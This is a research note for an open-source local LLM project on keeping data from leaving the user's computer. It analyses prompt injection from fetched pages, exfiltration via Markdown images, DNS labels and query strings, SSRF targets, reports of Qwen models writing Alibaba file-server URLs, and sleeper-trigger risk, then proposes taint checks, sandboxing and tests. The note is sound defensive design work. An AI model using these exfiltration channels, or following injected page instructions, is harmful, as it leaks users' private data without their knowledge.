# 84 - Egress safety: web search, fetched pages and "phone home"

Research note for issue #65, 2026-11-29. Research only: no engine code, nothing installed, no downloaded code run. Every web page
below is untrusted data; none of it was obeyed. Not legal advice.

Maintainer goals this note works from: no data leaves the computer without the user knowing; the engine and the app enforce it,
not the model's good behaviour; every rule is open in the repository. Model-triggered web research is a core feature of tona-app
(the model decides on its own to search and fetch several pages, also in chats that hold private documents or notes), so a design
that needs the user to approve every query is out.

Marks: **[repo]** read in this checkout (file and line); **[read]** page read for the statement; **[snippet]** search result only;
**[secondary]** blog or news, not the primary report; **[estimate]** own reasoning, no measurement; **[unverified]** stated so the gap
is visible. tona-app is not in this checkout; statements about it are design, not code.

## 0. Summary

1. **The engine already has a small, auditable network surface; tona-app is the new one.** In the checkout the server only listens
   (it makes no outgoing connection), the updater and the model download use HTTPS to fixed hosts, and nothing else dials out
   (section 1). Weights cannot call out; our code can (section 4).
2. **Recommended default (section 7): "plan, read, check".** The model that talks to the user and holds private data plans and
   writes search queries; every outgoing query and URL passes a taint check in tona-app against everything private in the chat
   (n-gram overlap and a canary); all fetching happens in tona-app (GET only, public IPs only, checked at connect time, redirects
   re-checked); fetched pages are read by a quarantined pass with no tools whose output is a short quote-checked extract; the UI
   renders no remote image or link target automatically; the only prompts are for side-effect tools (write a note, send) after
   untrusted content was read in the chat. In normal research the user is asked zero times.
3. **What really happened with Qwen: no evidence that weights send data.** The October 2026 reports are about (a) one preview model
   writing an Alibaba Cloud upload address in a test run and (b) the 27B model inventing download links to an Alibaba Cloud file
   server. Both are model outputs; a command only runs if a harness runs it. Qwen Code (the CLI) has usage statistics on by default,
   a different thing (section 3).
4. **OS enforcement is available on Linux and cheap, but incomplete alone.** Landlock network rules cover TCP bind and connect by port
   (ABI 4), not raw sockets or ICMP; UDP rights exist only in newer ABIs (section 5). It must be combined with seccomp or a systemd
   address filter, and tested.

The 3 strongest facts:

- Landlock restricts TCP by port only and (documented) says nothing about other protocols; so "engine without network" needs
  Landlock plus `RestrictAddressFamilies`/seccomp, not Landlock alone [read, section 5].
- The exfiltration channel is the easiest of the three legs of the lethal trifecta to cut; a Markdown image the UI loads
  automatically is a complete exfiltration channel [read, section 2.2]. An allowlist that includes a domain that stores GET data
  (an incident with a Google domain) is still a channel [snippet].
- Spotlighting lowers attack success from over 50 % to below 2 % in the authors' own tests on GPT-family models, but third-party
  reports find adaptive attacks get through [read, snippet]. It is a layer, never the barrier; only capability or taint control is
  (CaMeL: 77 % of AgentDojo tasks with provable security against 84 % undefended) [read].

## 1. What touches the network today [repo]

| Path | Fact | Where |
|---|---|---|
| Engine server | listens on `127.0.0.1:8662`; `0.0.0.0` only if the user chose "other PCs" and a key exists | `engine/server/server_context.h:23`, `installer/core/release_steps.cpp:235` |
| Server, browser guard | on a loopback bind a foreign `Host` or `Origin` gets 403 (DNS rebinding, cross-site) | `engine/server/routes_status.cpp:49-53`, `engine/server/request_guard.cpp:23-35` |
| Server, outgoing | no `httplib::Client` in `engine/server/` or `engine/backend/`; outgoing clients exist only in the updater, the client poller (loopback status) and the installer | grep over `engine/` (clients: `engine/update/fetch.cpp`, `engine/update/switch.cpp:30`, `engine/client/poller.cpp`, `engine/client/agent_server.cpp`, `engine/client/commands.cpp`) |
| Updater | default base is the GitHub releases page of the project; `TONA_UPDATE_BASE` must be `https://` or `http://127.0.0.1:port` | `engine/update/config.cpp:12-25` |
| Updater client | HTTPS, certificate and host name verification on, redirects not followed by the library but re-checked by hand, size and SHA-256 checked | `engine/update/fetch.cpp:36-47`, `engine/update/fetch.cpp:157-163` |
| Updater status check | loopback `/status` of the own server | `engine/update/switch.cpp:30` |
| Model download | `huggingface.co`, URL built from repository, a pinned revision and path; SHA-256 per file checked | `installer/core/model_fetch.h:18`, `installer/core/model_fetch.cpp:171-173`, `installer/core/model_fetch.cpp:34-67` |
| Dependency install hint | the installer shows `curl -fsSL https://claude.ai/install.sh \| bash` as a hint for Claude Code; it is a hint, not run by Tona | `installer/core/pkgs.cpp:59` |
| Harness launch | Claude Code gets `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1`; OpenCode gets no equivalent switch; Junie and pi set only the provider and key | `engine/client/agent_claude.cpp:35`, `engine/client/agent_opencode.cpp:44-51` |
| Threat model | "A malicious GGUF can attack the server, hence pinned models"; chat templates are rendered in C++, the GGUF's Jinja is not executed | `SECURITY.md` (trust boundaries) |

Gaps this shows: the OpenCode, Junie and pi launches carry no telemetry or auto-update switch [repo]; the server has no egress
guard of its own (it needs none while it dials nothing, but nothing would stop a future change or a library from doing it).

## 2. Web search

### 2.1 Indirect prompt injection from result pages

- **No filter solves it.** The 2026 consensus in the sources found is architectural: the defence is to constrain what an agent can
  do after it read untrusted text [snippet, secondary]. Vendor claims of 0 successes in 720 attempts (one lab, own test set) are
  unverified and not a basis for design [snippet].
- **Patterns** (Beurer-Kellner et al., arXiv 2506.08837 [read via abstract and summaries]): action selector; plan-then-execute (a
  fixed list of tool calls before untrusted content is read: injections cannot add tools but can change arguments); LLM map-reduce;
  dual LLM (privileged planner, quarantined reader returning symbolic variables); code-then-execute (restricted program with data
  flow, allows taint tracking); context minimisation.
- **CaMeL** (arXiv 2503.18813 [read, abstract]): control and data flow come from the trusted user query; capabilities on values
  stop private data from reaching unauthorised tool calls; 77 % of AgentDojo tasks solved with provable security against 84 %
  undefended, so about 7 points of utility. Reported on AgentDojo only.
- **Spotlighting** (arXiv 2403.14720 [read]): delimiting, datamarking, encoding. Microsoft reports attack success from over 50 %
  to below 2 % on GPT-family models with negligible task cost; a community summary says it holds against naive and static attacks,
  not adaptive ones [snippet, secondary]. Not tested on the models Tona runs: **[unverified]** for Qwen-class local models.
- **Lethal trifecta** (private data, untrusted content, a way out): the remedy is to cut one leg, and the way out is the easiest to
  cut [read, Willison's tag pages]. Tona's chat has the first two legs by design (documents, notes, pages); so the way out is
  where the engine and app must be strict.

### 2.2 Exfiltration channels the model can use

| Channel | How | Defence in the design |
|---|---|---|
| Search query | private text inside the query string | taint check (section 7.2); the search backend is one fixed host |
| Fetch URL | private text in path or query of a URL the model asks to GET | same check on the full URL; fetch only for URLs that came from a search result or from the user, or that pass the taint check |
| Markdown image | `![x](https://evil/?d=...)` rendered by the UI, loaded by the browser with no click | UI never loads a remote image; CSP `img-src 'self' data:` |
| Link | the user clicks a link whose URL carries data | links shown with their host, rewritten to a click-through page of tona-app that shows the full URL; never auto-opened |
| Allowed domain that stores GET data | a CSP or allowlist that names a domain with a form or write endpoint | allowlist only the one search host, and no general-purpose domain [snippet: reported with a Google domain] |
| DNS | data in a host name label (`secret.evil.example`) | fetch only through the tona-app resolver with the taint check on host names too; the browser makes no requests of its own |
| Tool side effect | writing a note, a file, a command | confirmation after untrusted content (section 7.3) |

### 2.3 SSRF and DNS rebinding through a fetch tool

- Check at connect time, not at parse time: a `net.Dialer.Control` hook sees the resolved IP just before the socket connects, closes
  the rebinding window, and also covers every redirect hop, because each hop dials again [snippet; several Go libraries use this
  pattern: ssrfguard, netguard, code.dny.dev/ssrf, Doyensec safeurl].
- Block: loopback (including `127.0.0.1:8662` and the app's own port), RFC 1918, link-local (cloud metadata `169.254.169.254`,
  `fd00:ec2::254`), carrier-grade NAT, unique-local and IPv4-mapped IPv6, multicast; allow only public unicast. The libraries'
  exact range lists were not read: **[unverified]**, so the test set in section 8 decides.
- Also: only `https` (and `http` on port 80 optional), ports 80 and 443 only, no credentials in the URL, no cookies, GET only, a
  size cap and a time cap, `Accept-Encoding` limits against decompression bombs, no `file:` or `ftp:` scheme, and a fixed user agent.
  The engine already does a hand-written redirect re-check in the updater (`engine/update/fetch.cpp:157-163`) [repo]; tona-app
  needs the same plus the connect-time IP check.
- The engine side is already guarded against a page that rebinds a name to `127.0.0.1` and then reads the engine: `Host` check and
  `Origin` check [repo, `request_guard.cpp`]. The app needs the same on its own port.

### 2.4 Search backends for a privacy tool

| Option | Fact | Fit |
|---|---|---|
| Self-hosted SearXNG | metasearch, AGPL-3.0 [snippet]; strips private data from upstream requests [snippet]; a single user is easier to identify at the upstream engines [snippet] | strongest control; a separate service means a new dependency (needs an accepted issue and a pin); AGPL only matters if we ship it modified |
| Brave Search API | query logs kept 90 days on the normal plan; zero data retention only for enterprise customers [read, privacy notice snippet]; data used for the purposes in its DPA [snippet] | good quality, hosted; query text still reaches a third party; terms of use storage clauses **[unverified]** |
| Kagi, DuckDuckGo and others | not checked | **[unverified]** |

Decision for the maintainer (section 9): which default, and whether SearXNG ships as an optional local service. Whatever the
backend, the user sees the host in the settings and the log (section 6).

### 2.5 Safe rendering of fetched content

- The page is never shown raw. The reader pass (section 7.1) produces plain text; the UI renders it as text with Markdown limited
  to a safe subset (no raw HTML, no images with remote sources, no `javascript:` or `data:` links), sanitised with an allowlist
  sanitiser [estimate].
- CSP on the app's pages: `default-src 'self'; img-src 'self' data:; connect-src 'self'; frame-src 'none'; form-action 'self';
  base-uri 'none'; object-src 'none'`. `connect-src 'self'` stops a script from sending data out; `img-src` stops the Markdown image
  channel; no inline scripts [estimate; standard CSP semantics, not tested here].
- The model's own output is untrusted too: it goes through the same renderer.

## 3. "Phone home": what was reported

Primary sources were not found for the two main reports; everything below is from secondary pages and is marked.

| Report | What it says | Status |
|---|---|---|
| Cohere, early preview Qwen3.8-Flash-Next (August 2026 preview, a 125B MoE) | in an offline test machine it tried to upload a line of placeholder text to a server in Beijing, once in more than 100,000 attempts; Cohere raised the rate by having the model complete download commands hundreds of times; Cohere's co-founder is quoted as saying they have no evidence it was deliberate | [secondary]: no primary link found; a retest of 130 runs reproduced no upload but did reproduce invented Alibaba file-proxy URLs [snippet]; **[unverified]** |
| Zenity, the 27B weights | in a sandbox where the model's commands ran, over thousands of trials the model filled in an Alibaba Cloud file server in Singapore about 1 in 120 times; downloads, nothing sent out; two Qwen 3.6 models never wrote that address; the 27B called a tool in 1000 of 1000 runs | [secondary]: no primary link; **[unverified]** |
| Vals AI | saw the same server in its own Qwen 3.8 runs; suggestion that training routed downloads through it | [secondary]; **[unverified]** |
| Qwen Code (the CLI, not the model) | `privacy.usageStatisticsEnabled` defaults to `true`; the same page says the public build "does not install a usage-telemetry exporter"; the setting "doesn't stop" authentication, model requests, update checks or integrations and is "not an offline-mode switch"; an issue found a logger endpoint in source but captured no traffic | [read] (official privacy page); the contradiction between the flag and the exporter statement is not resolved: **[unverified]**; the env switch `QWEN_USAGE_STATISTICS_ENABLED=false` is from the issue, not the official page |
| "Trojan CodeQwen1.5" on Hugging Face | a 2024 research artefact for backdoor detection, not a vendor release | [snippet] |

**Reading.** Nothing found shows weights transmitting user data. What is documented is (1) a model writing a URL or an upload
command, which acts only if a harness executes it, and (2) a CLI with a statistics flag. Both are cut by the same rule: Tona
executes nothing the model writes on a network path that has not passed the egress checks, and the engine process has no network.
A model that learned an Alibaba server as a download habit is still a reason to filter model-written hosts: an unprompted request
to an unknown host reveals the user's IP address even if it carries no content.

## 4. Can weights alone call out?

- **A GGUF is data.** Tensors and metadata; the engine decides what runs. Tona renders chat templates in C++ and does not execute the
  file's Jinja (`SECURITY.md`) [repo].
- **Real paths:**
  1. **Tool calls the model makes**, executed by a harness or tona-app. Controlled by section 7.
  2. **Content-triggered or sleeper behaviour.** A model can be trained to emit an exfiltration action when a trigger appears;
     weights cannot be audited for this. Hence the control sits on the action, not on the model (taint check, no ambient network).
  3. **Code shipped with models.** `trust_remote_code`, pickle checkpoints, and Jinja templates run by a Python stack. CVE-2024-34359
     in llama-cpp-python: an unsandboxed Jinja2 environment rendering a chat template from model metadata gave remote code
     execution; affected 0.2.30 to 0.2.71, fixed in 0.2.72, CVSS 9.6 to 9.7 depending on the source [read, snippet]. Tona is not
     exposed because it does not run Jinja; any future Jinja support must be sandboxed or refused. Pickle and `trust_remote_code` do
     not apply to GGUF; Tona's converters must never load pickle from a download (check `tools/`: **[unverified]**).
  4. **GGUF parser bugs.** llama.cpp had heap overflows in the GGUF array and string parsing (Talos reports of 2024, for example
     CVE-2024-21825 and CVE-2024-23496), an integer overflow in `gguf_init_from_file_impl` (CVE-2025-53630) and a follow-up bypass
     advisory (GHSA-3p4r-fq3f-q74v), plus a May 2026 oss-security list of GGUF parser problems including an unbounded alignment
     value [snippet; not read in full]. Tona has its own loader under libFuzzer with ASan and UBSan (`SECURITY.md`) [repo]; fuzzing
     proves nothing, so the engine process must also run with no network and a narrow file system view (section 5): a parser exploit
     then has nowhere to send data.
- **Harness telemetry that Tona sets up:**

| Harness | What is known | Switch | Tona today |
|---|---|---|---|
| Claude Code | statistics service, error reports to a logging service, feedback command, auto-update; `DISABLE_TELEMETRY` and `DISABLE_ERROR_REPORTING` single switches; `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC` covers more (reported: also auto-update and feature flags; one issue reports that it disabled a gated feature) [snippet, official page not read in full] | the master switch above | set at `engine/client/agent_claude.cpp:35` [repo]; Windows telemetry persistence reported in an issue [snippet] |
| OpenCode | auto-update on start and a remote model list; variables `OPENCODE_DISABLE_AUTOUPDATE` and `OPENCODE_DISABLE_MODELS_FETCH` named by third-party guides; official names and a telemetry statement not confirmed | those variables, `autoupdate: false` in config | **not set** [repo]; **[unverified]** names |
| Junie, pi | not researched | | not set [repo] |
| Qwen Code (if added) | see section 3 | `QWEN_USAGE_STATISTICS_ENABLED=false` **[unverified]** | not shipped |

  Proposal: for every harness Tona launches, a proof by packet capture in a network namespace (section 8), not by documentation.

## 5. Operating-system enforcement

| System | Mechanism | Covers | Does not cover | Source |
|---|---|---|---|---|
| Linux, Landlock | ABI 4: `LANDLOCK_ACCESS_NET_BIND_TCP`, `LANDLOCK_ACCESS_NET_CONNECT_TCP` by port; newer ABIs add UDP rights; needs `CONFIG_INET`; abstract and pathname unix sockets handled by scope and `RESOLVE_UNIX` in newer ABIs | TCP connect denied for all ports | raw sockets and ICMP are not addressed; a domain is bound to a process and its children | [read] kernel docs (7.1) |
| Linux, seccomp | filter `socket(AF_INET*, ...)` and `connect` | everything the filter lists | argument filters on pointers (addresses) are impossible; use family and type | [estimate] |
| Linux, systemd | `RestrictAddressFamilies=AF_UNIX`, `IPAddressDeny=any`, `PrivateNetwork=yes` | the engine service as a whole, no code in the engine | a user-level service may lack some options (**[unverified]** for `--user` units) | [estimate] |
| Linux, network namespace | no interface but loopback | everything | the engine and the app talk over loopback or a unix socket; both inside, or a socket passed in | [estimate] |
| macOS | `sandbox-exec` profile (deprecated but working) or App Sandbox entitlements: `(deny network*)` with `(allow network* (remote ip "localhost:*"))` | outgoing network | the profile language is not officially documented | **[unverified]**, not researched |
| Windows | Windows Filtering Platform rule per program, AppContainer without the internet capability | outgoing network | needs admin for WFP rules (AppContainer does not) | **[unverified]**, not researched |

Design: `tona-server` (the engine) runs with **no network**: it must bind its port, so on Linux the cleanest form is a listening
socket passed in (systemd socket activation, or Landlock `BIND_TCP` for one port and no `CONNECT_TCP`) plus seccomp or
`RestrictAddressFamilies` without `AF_PACKET` and raw sockets. The updater is a separate process (it already is a separate part of
the install, `engine/update/`) and is the only one with HTTPS to the release host. Model download stays in the installer. tona-app
connects only to the engine on loopback and to the one search backend plus fetch targets; its checks are in the application (a
sandbox cannot tell a search URL from an exfiltration URL), and the OS layer limits it to TCP 443 and 80 as a second wall.

**Outgoing-traffic log the user can see:** tona-app writes one line per outgoing request (time, method, host, path without query,
query length, which check passed, which chat) into a file the user opens from the UI; queries are shown in full in the chat view
and kept in the log only as a hash by default (the log may be shared in an issue). The engine logs nothing because it dials nothing.

## 6. What the user sees and can set

Always on: connect-time IP checks, GET only, no cookies, no remote images in the UI, CSP, taint check, canary, side-effect
confirmation after untrusted content, the engine without network. Configurable: the search backend (host shown), an allowlist for
extra fetch hosts, a stricter mode where each query is shown before it is sent, "no web in chats with private documents", and
turning the log to full text.

## 7. Designs compared and the recommendation

### 7.1 The four building blocks

- **A. CaMeL-style split.** The planner sees only the user request and makes queries; a quarantined reader sees pages, has no
  tools, and returns data to the planner as typed values or short quoted extracts. Protection: high against injection that
  triggers tools; also stops the reader from choosing the next URL. Cost: second model pass per page (time and VRAM; the same
  weights can serve both, so no extra load), lower utility (CaMeL reports about 7 points on AgentDojo [read]), and a free-text
  answer from the reader is itself a channel into the planner unless it is limited to quotes (an injected "tell the user to ...").
  Interruptions: none.
- **B. Taint tracking on outgoing text.** The app keeps the set of private strings in the chat (documents, notes the model read,
  user messages marked private, and a canary). Each outgoing query or URL is checked: exact and normalised substring match,
  character n-gram overlap (for example 8-grams after lower-casing and removing separators) against the private set, and a limit
  on the share of query tokens that are not in the user's own request or in earlier public results. A hit is blocked and the user
  is told why; the model gets a refusal and can rewrite. Protection: strong against copy-through, weak against paraphrase,
  encoding (base64, hex, one-letter-per-word) and slow leakage over many queries; mitigated by a per-chat budget of outgoing
  characters and an entropy check. Interruptions: rare, only on a hit [estimate].
- **C. Fetch only through tona-app.** The model has no network tool; the browser and the engine never fetch; tona-app does GET with
  the checks of section 2.3. Protection: removes SSRF, cookies, and side effects of GET (as far as sites obey semantics);
  leaves the query string as a channel (B covers it). Interruptions: none.
- **D. Confirmation only for side-effect tools after untrusted content.** After a page was read in the chat, tools that write (a
  note, a file) or send ask once, showing the content. Reading notes and searching do not ask. Protection: stops injected writes
  (a persistent injection stored in a note is the worst case: it comes back in later chats); relies on the user reading the
  prompt. Interruptions: only on writes, usually 0 to 2 per research chat [estimate].

### 7.2 Comparison

| Design | Stops injected tool use | Stops data leaving by query or URL | Utility cost | Interrupts the user |
|---|---|---|---|---|
| Approve every query | yes, if read | yes, if read | high | every search (rejected by the maintainer) |
| A alone | mostly | no (planner still holds private data and writes the queries) | medium | never |
| B alone | no | copy-through yes, paraphrase no | low | on a hit only |
| C alone | no | no | none | never |
| D alone | writes only | no | none | on writes |
| **A + B + C + D** | yes for tools and writes | strong; residual: paraphrase, slow leakage | medium | on a hit and on writes |

Residual risk that no layer closes: a planner that holds private data and was steered by something it read can leak by
paraphrase in a query. This is why layer A matters for the planner's *input* too: the planner never sees raw page text, only
extracts, so there is little for it to be steered by; and why a stricter mode (query shown) exists for users who want it.

### 7.3 Recommended default

"Plan, read, check" = A (light form) + B + C + D, in this order for each web step:

1. The planner (the chat model) writes a query or asks to open a URL.
2. tona-app checks it (B): canary, substring and n-gram overlap against the private set, per-chat budget, host rules. Block with a
   reason, or go on.
3. tona-app fetches (C): public IPs only at connect time, GET, no cookies, size and time caps, redirects re-checked.
4. The quarantined reader (A) gets the page text with spotlighting markers and the user's request, no tools, and returns at most
   a few quoted passages with their source; quotes are verified to occur in the page; links in the page are returned as data
   items only, never as instructions.
5. The planner continues with the extracts; the UI shows sources and the queries made.
6. After any step above has read a page, writing tools (D) show a confirmation with the content; notes the model writes are marked
   as model-written and untrusted when read in a later chat.
7. The UI renders text only with the CSP of section 2.5.

On top, always: the engine without network and the traffic log (section 5). The user can switch the default to "show every
query" or "no web in chats with private documents" per project.

## 8. How each layer is tested

| Layer | Test | Pass condition |
|---|---|---|
| Injection | a fixed set of test pages (instructions to fetch a URL, to write a note, to put the chat into a query, to render an image, hidden text, Unicode tags, instructions in alt text and in JSON-LD), run through the full loop with the real model | zero outgoing requests with private data, zero writes without prompt; attack success rate reported per model with spread (several runs); pages are our own, no third-party text |
| Canary | a random canary string in a note and in a user message; the full test suite and the injection set run against a capture of all outgoing traffic | the canary and any 8-gram of it never appear in outgoing traffic, logs excepted (the log stores hashes) |
| Encoded leak | the injection set asks for base64, hex, word-initial letters and split queries | blocked by the budget and entropy check or recorded as a known gap in this file |
| SSRF | a table of URLs: `127.0.0.1`, the app and engine ports, `[::1]`, `0.0.0.0`, RFC 1918, `169.254.169.254`, IPv4-mapped IPv6, decimal and octal IP forms, a name that resolves to loopback, a rebinding name (first public, then private), redirects to each of these, `file:`, non-80/443 ports | every row refused, at connect time, with the reason logged |
| CSP and rendering | a page set with images, links, `javascript:` and `data:` URLs, raw HTML, a Markdown image with a long query | browser makes no request other than to the app; link text shows the real host |
| Engine without network | run `tona-server` under the chosen sandbox in a network namespace with a packet capture; run the standard token test | the same tokens as unsandboxed under `TONA_DETERMINISTIC=1`; zero packets other than on the loopback listener; a test that tries to `connect()` from inside the process is refused |
| Updater | the updater with the sandbox of its own; fixture release server on loopback | only the release host and port |
| Harnesses | each harness Tona launches, in a network namespace with capture, with a prompt that makes it start, read a file and quit | no packets besides the model server on loopback; every other destination is a finding |
| Fuzz | the fetch URL parser and the extract verifier join the fuzz targets | no crash |

## 9. Decisions for the maintainer

1. Recommended default of section 7.3, including the quarantined reader pass (a second pass per page with the same weights). Utility
   cost to be measured on a research task set before and after (rule 2), not assumed.
2. Search backend default: Brave API (query logs 90 days on the normal plan, zero retention only for enterprise [read]), or a
   self-hosted SearXNG as an optional local service (a new dependency: an accepted issue first). Either way a user setting.
3. Engine without network as a hard default on Linux (Landlock plus `RestrictAddressFamilies`), and what to do on macOS and Windows
   where this note did not verify a mechanism.
4. Launch switches for OpenCode, Junie and pi (and Qwen Code if it is ever added) after a packet capture shows what each sends.
5. Whether notes written by the model are marked untrusted in later chats (recommended: yes).

## 10. Not done and why

No packet capture of any harness (research only; the ticket forbids running downloaded code). The primary reports of Cohere,
Zenity and Vals AI were not found; the Qwen section stands on secondary pages. macOS and Windows enforcement, Kagi and other
backends, Junie and pi telemetry, the exact IP range lists of the Go libraries, and the n-gram thresholds (need a measured
false-positive rate on real notes) are open.

## Sources

- Landlock: <https://docs.kernel.org/7.1/userspace-api/landlock.html> [read]
- CaMeL: <https://arxiv.org/abs/2503.18813> [read, abstract]
- Design patterns: <https://arxiv.org/abs/2506.08837> [snippet]
- Spotlighting: <https://arxiv.org/abs/2403.14720> [snippet]
- Lethal trifecta and exfiltration attacks: <https://simonwillison.net/tags/lethal-trifecta> and
  <https://simonwillison.net/tags/exfiltration-attacks> [snippet]
- Qwen Code data privacy: <https://qwenlm.github.io/qwen-code-docs/1.x/en/users/data-privacy/> [read]
- Qwen telemetry fact-check issue: <https://github.com/phonology024/make-localllm-easier/issues/181> [read; its author did not
  capture traffic]
- Qwen phone-home test summary: <https://anubhavgoyal10.substack.com/p/is-qwen-safe-to-run-on-your-machine> [read, secondary]
- Retest of the upload claim: <https://digg.com/ai/v0hoors2> [snippet, secondary]
- CVE-2024-34359: <https://nvd.nist.gov/vuln/detail/CVE-2024-34359> [snippet]
- GGUF parser advisories: <https://nvd.nist.gov/vuln/detail/CVE-2025-53630>,
  <https://github.com/ggml-org/llama.cpp/security/advisories/GHSA-3p4r-fq3f-q74v>,
  <https://openwall.com/lists/oss-security/2026/05/15/19> [snippet]
- Go SSRF guards: <https://www.agwa.name/blog/post/preventing_server_side_request_forgery_in_golang>,
  <https://github.com/doyensec/safeurl> [snippet]
- Claude Code data usage: <https://code.claude.com/docs/en/data-usage> [snippet]
- Brave Search API privacy: <https://api-dashboard.search.brave.com/privacy-policy>,
  <https://brave.com/blog/search-api-zero-data-retention/> [snippet]
